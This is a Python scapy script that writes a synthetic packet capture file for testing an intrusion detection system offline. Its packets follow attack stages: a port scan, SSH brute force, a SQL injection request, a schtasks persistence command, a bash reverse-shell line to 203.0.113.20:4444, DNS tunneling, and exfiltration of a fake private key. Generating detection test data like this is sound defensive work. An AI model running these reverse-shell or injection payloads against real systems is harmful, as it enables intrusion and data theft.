"""
Builds test.pcap: SYNTHETIC traffic for testing your own IDS offline.
Nothing is sent on any network - the packets are only written to a file.

    python gen_test_pcap.py                       # writes test.pcap
    python app.py --pcap test.pcap --normal --local-ip 192.168.1.96

Addresses are made up (private ranges + 203.0.113.x, a documentation range).
"""
import sys
from scapy.all import Ether, IP, TCP, UDP, ICMP, DNS, DNSQR, Raw, wrpcap

LOCAL = sys.argv[1] if len(sys.argv) > 1 else "192.168.1.96"   # the machine running the IDS
ATTACKER = "192.168.1.50"
INFECTED = "192.168.1.60"
C2_SERVER = "203.0.113.9"
EXFIL_DST = "93.184.216.34"   # must be a PUBLIC address: documentation ranges count as private

pkts = []
t = 1_700_000_000.0


def add(pkt, ts):
    pkt.time = ts
    pkts.append(pkt)


def tcp(src, dst, dport, flags="S", payload=b"", sport=40000):
    p = Ether() / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags=flags)
    return p / Raw(payload) if payload else p


def dns_q(src, name, dst="192.168.1.1"):
    return Ether() / IP(src=src, dst=dst) / UDP(sport=50000, dport=53) / DNS(rd=1, qd=DNSQR(qname=name))


# ---- normal traffic ----
for i in range(15):
    add(dns_q(LOCAL, f"example{i}.com"), t + i * 1.5)
    add(tcp(LOCAL, "93.184.216.34", 443, flags="PA", payload=b"hello", sport=50000 + i), t + i * 1.5 + 0.2)

# ---- 1. Reconnaissance ----
t += 30
for i, port in enumerate(range(20, 45)):                      # port scan
    add(tcp(ATTACKER, LOCAL, port), t + i * 0.1)
for i in range(12):                                            # host sweep
    add(Ether() / IP(src=ATTACKER, dst=f"192.168.1.{100 + i}") / ICMP(type=8), t + 5 + i * 0.1)
for i in range(45):                                            # DNS enumeration
    add(dns_q(ATTACKER, f"host{i}.corp.local"), t + 8 + i * 0.1)

# ---- 2. Weaponization ----
t += 20
add(tcp(ATTACKER, LOCAL, 8080, flags="PA", payload=b"PK..word/vbaProject.bin.."), t)

# ---- 3. Delivery ----
t += 8
add(tcp(ATTACKER, LOCAL, 80, flags="PA", payload=b"GET /update.exe HTTP/1.1\r\nHost: x\r\n\r\n"), t)
add(tcp(ATTACKER, LOCAL, 25, flags="PA",
        payload=b'Content-Disposition: attachment; filename="invoice.docm"\r\n'), t + 1)

# ---- 4. Exploitation ----
t += 8
for i in range(20):                                            # brute force on SSH
    add(tcp(ATTACKER, LOCAL, 22, sport=41000 + i), t + i * 0.5)
add(tcp(ATTACKER, LOCAL, 80, flags="PA", payload=b"GET /item?id=1 union select 1,2,3 HTTP/1.1\r\n\r\n"), t + 11)

# ---- 5. Installation ----
t += 20
add(tcp(ATTACKER, LOCAL, 8080, flags="PA", payload=b"cmd /c schtasks /create /tn upd /tr x.exe"), t)

# ---- 6. Command & Control ----
t += 8
add(tcp(INFECTED, "203.0.113.20", 4444, flags="PA",
        payload=b"bash -i >& /dev/tcp/203.0.113.20/4444 0>&1"), t)          # reverse shell signature
for i in range(8):                                                           # beaconing every 5 s
    add(tcp(INFECTED, C2_SERVER, 443, sport=42000 + i), t + 2 + i * 5)
for i in range(6):                                                           # DNS tunneling
    add(dns_q(INFECTED, ("a1b2c3d4e5f6" * 6)[:62] + f"{i}.tunnel.example"), t + 3 + i * 2)

# ---- 7. Actions on Objectives ----
t += 60
for i in range(25):                                            # bulk UDP out to a public address
    add(Ether() / IP(src=LOCAL, dst=EXFIL_DST) / UDP(sport=50000, dport=5000) / Raw(b"A" * 1450), t + i * 0.2)
add(tcp(LOCAL, EXFIL_DST, 8081, flags="PA", payload=b"-----BEGIN RSA PRIVATE KEY-----\nMIIE..."), t + 6)

pkts.sort(key=lambda p: p.time)
wrpcap("test.pcap", pkts)
print(f"test.pcap written: {len(pkts)} packets (IDS machine = {LOCAL})")
